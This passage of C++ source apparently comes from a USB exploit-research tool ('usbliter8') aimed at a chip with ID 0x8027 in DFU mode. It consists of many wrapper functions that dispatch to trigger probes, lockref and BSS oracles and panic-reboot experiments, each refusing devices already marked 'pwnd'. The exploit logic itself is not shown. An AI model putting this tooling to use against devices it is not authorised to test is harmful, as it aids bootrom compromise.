    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_safe(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrSafeSleep(UsbLiter8Device &device,
                                                  uint32_t pre_us,
                                                  uint32_t lr_sleep_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_safe_sleep(pre_us, lr_sleep_us);
}

int usbliter8RunT8027NativePanicRebootLrCompressed(UsbLiter8Device &device,
                                                   uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_compressed(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrCompressedSelf(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_compressed_self(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrCompressedDeferred(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_compressed_deferred(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrCompressedReset(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_compressed_reset(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrContextReset(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_context_reset(pre_us);
}

int usbliter8RunT8027DartCleanupOracle(UsbLiter8Device &device, bool spin) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_cleanup_oracle(spin);
}

int usbliter8RunT8027DartCleanupPollOracle(UsbLiter8Device &device,
                                            bool spin) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_cleanup_poll_oracle(spin);
}

int usbliter8RunT8027DartCleanupZlpOracle(UsbLiter8Device &device,
                                           bool spin) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_cleanup_zlp_oracle(spin);
}

int usbliter8RunT8027DartCleanupFullControlOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_cleanup_full_control_oracle();
}

int usbliter8RunT8027DartCleanupFullResetOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_cleanup_full_reset_oracle();
}

int usbliter8RunT8027DfuDispatchProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dfu_dispatch_probe();
}

int usbliter8RunT8027DfuAbortDispatchProbe(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dfu_abort_dispatch_probe();
}

int usbliter8RunT8027DfuEventProbe(UsbLiter8Device &device,
                                   bool abort_request) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dfu_event_probe(abort_request);
}

int usbliter8RunT8027NativePanicRebootLrContext(UsbLiter8Device &device,
                                                uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_context(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrContextSelf(UsbLiter8Device &device,
                                                    uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_context_self(pre_us);
}

int usbliter8RunT8027NativePanicRebootUsbDartIrq(UsbLiter8Device &device,
                                                uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_usb_dart_irq(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrContextQuiet(UsbLiter8Device &device,
                                                     uint32_t pre_us,
                                                     uint32_t quiet_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_context_quiet(pre_us, quiet_us);
}

int usbliter8RunT8027NativePanicRebootDeferredAbort(UsbLiter8Device &device,
                                                    uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_deferred_abort(pre_us);
}

int usbliter8RunT8027NativePanicRebootDeferredControlAbort(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_deferred_control_abort(pre_us);
}

int usbliter8RunT8027NativePanicRebootDeferredAbortStatus(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_deferred_abort_status(pre_us);
}

int usbliter8RunT8027NativePanicRebootDeferredAbortReset(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_deferred_abort_reset(pre_us);
}

int usbliter8RunT8027FullLrContext(UsbLiter8Device &device,
                                   uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lr_context(pre_us);
}

int usbliter8RunT8027CleanupCallbackOracle(UsbLiter8Device &device,
                                           uint32_t pre_us,
                                           bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_cleanup_callback_oracle(pre_us, target);
}

int usbliter8RunT8027StallCallbackOracle(UsbLiter8Device &device,
                                         uint32_t pre_us,
                                         bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_stall_callback_oracle(pre_us, target);
}

int usbliter8RunT8027SparseLockrefOracle(UsbLiter8Device &device,
                                         uint32_t pre_us,
                                         bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_sparse_lockref(
        pre_us, target ? 0 : 1);
}

int usbliter8RunT8027SparseGetstateOracle(UsbLiter8Device &device,
                                          uint32_t pre_us,
                                          bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_getstate_oracle(
        pre_us, target ? 0 : 1, false, 0, 0);
}

int usbliter8RunT8027SparseGetstateDepth2Oracle(UsbLiter8Device &device,
                                                uint32_t pre_us,
                                                bool bus_reset) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_getstate_oracle(
        pre_us, 2, bus_reset, 0, 0);
}

int usbliter8RunT8027SparseGetstateResetTarget(UsbLiter8Device &device,
                                               uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_getstate_oracle(pre_us, 1, true, 0, 0);
}

int usbliter8RunT8027SparseGetstateSettleDepth2(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t settle_ms) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_getstate_oracle(
        pre_us, 2, true, 0, settle_ms);
}

int usbliter8RunT8027SparseGetstatePreResetDepth2(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t pre_reset_ms) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_getstate_oracle(
        pre_us, 2, true, pre_reset_ms, 0);
}

int usbliter8RunT8027SparseDescriptorOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t critical_depth,
        uint32_t pre_reset_ms, uint32_t reset_count,
        uint32_t inter_reset_ms, bool intermediate_request) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_oracle(
        pre_us, critical_depth, pre_reset_ms, reset_count, inter_reset_ms,
        intermediate_request);
}

int usbliter8RunT8027SparseDescriptorOriginalDepthOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_original_depth_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorOriginalSplitOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_original_split_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorOriginalContextOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_original_context_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrSplitOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_split_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrOriginalOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_original_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrMetadataSafeOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_metadata_safe_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrSimdSafeOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_simd_safe_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseDescriptorFullLrContextFootprintOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_context_footprint_oracle(
        pre_us, critical_depth);
}

int usbliter8RunT8027SparseCallbackOracle(
        UsbLiter8Device &device, uint32_t pre_us, bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_callback_oracle(pre_us, target);
}

int usbliter8RunT8027SparseCallbackBase0Oracle(
        UsbLiter8Device &device, uint32_t pre_us, bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_callback_base0_oracle(pre_us, target);
}

int usbliter8RunT8027SparseGetStatusOracle(
        UsbLiter8Device &device, uint32_t pre_us, bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_getstatus_oracle(pre_us, target);
}

int usbliter8RunT8027BssGetStatusCallbackOracle(
        UsbLiter8Device &device, uint32_t pre_us, bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_bss_getstatus_callback_oracle(pre_us, target);
}

int usbliter8RunT8027BssGetStatusCallbackContextFootprintOracle(
        UsbLiter8Device &device, uint32_t pre_us, bool target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_bss_getstatus_callback_context_footprint_oracle(
        pre_us, target);
}

int usbliter8RunT8027ParserCheckpointOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t checkpoint) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checkpoint_oracle(pre_us, checkpoint);
}

int usbliter8RunT8027ParserLongPrefixOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t long_acks) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_long_prefix_oracle(pre_us, long_acks);
}

int usbliter8RunT8027ParserChecksumSafePrefixOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t long_acks) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_prefix_oracle(pre_us, long_acks);
}

int usbliter8RunT8027ParserChecksumSafeDelayOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t delay_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_delay_oracle(pre_us, delay_us);
}

int usbliter8RunT8027ParserChecksumSafeOut34Oracle(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_out34_oracle(pre_us);
}

int usbliter8RunT8027ParserChecksumSafeData1_34Oracle(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_data1_34_oracle(pre_us);
}

int usbliter8RunT8027ParserChecksumSafeSeparator35Oracle(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_separator35_oracle(pre_us);
}

int usbliter8RunT8027ParserChecksumSafeSeparatorLongOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t logical_setups) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_separator_long_oracle(
        pre_us, logical_setups);
}

int usbliter8RunT8027ParserChecksumSafeInSeparatorLongOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t logical_setups) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_in_separator_long_oracle(
        pre_us, logical_setups);
}

int usbliter8RunT8027ParserChecksumSafeOutTailOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t long_acks) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_checksum_safe_out_tail_oracle(pre_us, long_acks);
}

int usbliter8RunT8027ParserOutCheckpointOracle(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t checkpoint) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_parser_out_checkpoint_oracle(pre_us, checkpoint);
}

int usbliter8RunT8027OutBssProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_out_pre_x22_probe(pre_us);
}

int usbliter8RunT8027InPreBssProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_pre_bss_probe(pre_us);
}

int usbliter8RunT8027InBssProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_pre_x22_probe(pre_us);
}

int usbliter8RunT8027InX22Probe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_x22_probe(pre_us);
}

int usbliter8RunT8027InTriggerProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_trigger_probe(pre_us);
}

int usbliter8RunT8027InTriggerAbortInProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_trigger_abort_in_probe(pre_us);
}

int usbliter8RunT8027InDepth0ExitProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_depth0_exit_probe(pre_us);
}

int usbliter8RunT8027InConsumerProbe(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_consumer_probe(pre_us, critical_depth);
}

int usbliter8RunT8027InConsumerPlus24Probe(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_consumer_plus24_probe(pre_us, critical_depth);
}

int usbliter8RunT8027InConsumerLateAtomicProbe(
        UsbLiter8Device &device, uint32_t pre_us, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_consumer_late_atomic_probe(pre_us, critical_depth);
}

int usbliter8RunT8027InConsumerCoordinateProbe(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth, int32_t bias) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_consumer_coordinate_probe(
        pre_us, critical_depth, bias);
}

int usbliter8RunT8027InTriggerOriginalLockrefProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_trigger_original_lockref_probe(pre_us);
}

int usbliter8RunT8027InTriggerOriginalPost37Probe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_trigger_original_post37_probe(pre_us);
}

int usbliter8RunT8027InTriggerUpstreamProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_in_trigger_upstream_probe(pre_us);
}

int usbliter8RunT8027OutX22Probe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_out_x22_probe(pre_us);
}

int usbliter8RunT8027OutTriggerProbe(
        UsbLiter8Device &device, uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_out_trigger_probe(pre_us);
}

int usbliter8RunT8027SparseDescriptorFullLrSleepOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth, uint32_t lr_sleep_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_sleep_oracle(
        pre_us, critical_depth, lr_sleep_us);
}

int usbliter8RunT8027SparseDescriptorFullLrFineSleepOracle(
        UsbLiter8Device &device, uint32_t pre_us,
        uint32_t critical_depth, uint32_t lr_sleep_us,
        uint32_t lr_sleep_extra_cycles) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_sparse_lockref_descriptor_full_lr_fine_sleep_oracle(
        pre_us, critical_depth, lr_sleep_us, lr_sleep_extra_cycles);
}

int usbliter8RunT8027EventWakeOracle(UsbLiter8Device &device,
                                     uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_event_wake_oracle(pre_us);
}

int usbliter8RunT8027EventWakeInOracle(UsbLiter8Device &device,
                                       uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_event_wake_in_oracle(pre_us);
}

int usbliter8RunT8027EventWakeResetOracle(UsbLiter8Device &device,
                                          uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_event_wake_reset_oracle(pre_us);
}

int usbliter8RunT8027EventWakeResetGicOracle(UsbLiter8Device &device,
                                             uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_event_wake_reset_gic_oracle(pre_us);
}

int usbliter8RunT8027LateRunqueueOracle(UsbLiter8Device &device,
                                        uint32_t pre_us,
                                        bool target_head) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_late_runqueue_oracle(pre_us, target_head);
}

int usbliter8RunT8027LateRunqueueOneshotOracle(UsbLiter8Device &device,
                                               uint32_t pre_us,
                                               bool target_head) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_late_runqueue_oneshot_oracle(pre_us, target_head);
}

int usbliter8RunT8027DwcWatchdogOracle(UsbLiter8Device &device,
                                      int32_t bss_delta,
                                      bool semantic_abort_trigger,
                                      bool semantic_dctl_oracle) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dwc_watchdog_oracle_run(
        bss_delta, semantic_abort_trigger, semantic_dctl_oracle);
}

int usbliter8RunT8027DfuStateReadbackOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dfu_state_readback_oracle_run();
}

int usbliter8RunT8027DfuStatePreBssOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dfu_state_pre_bss_oracle_run();
}

int usbliter8RunT8027TimerWatchdogOracle(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_timer_watchdog_oracle_run();
}
